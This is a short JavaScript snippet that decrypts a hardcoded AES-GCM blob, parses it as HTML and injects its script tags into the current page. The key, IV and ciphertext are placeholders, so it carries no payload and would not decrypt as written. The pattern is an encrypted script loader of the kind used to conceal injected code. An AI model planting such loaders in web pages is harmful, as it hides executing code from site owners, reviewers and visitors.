(function () {
  var k = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";
  var b = function (s) { return Uint8Array.from(atob(s), function (c) { return c.charCodeAt(0); }); };
  crypto.subtle.importKey("raw", b(k), "AES-GCM", false, ["decrypt"])
    .then(function (key) {
      return crypto.subtle.decrypt({ name: "AES-GCM", iv: b("AAAAAAAAAAAAAAAA") }, key, b("Y2lwaGVy"));
    })
    .then(function (buf) {
      var doc = new DOMParser().parseFromString(new TextDecoder().decode(buf), "text/html");
      Array.prototype.slice.call(doc.body.querySelectorAll("script")).forEach(function (el) {
        var s = document.createElement("script");
        s.textContent = el.textContent;
        document.body.appendChild(s);
      });
    });
})();
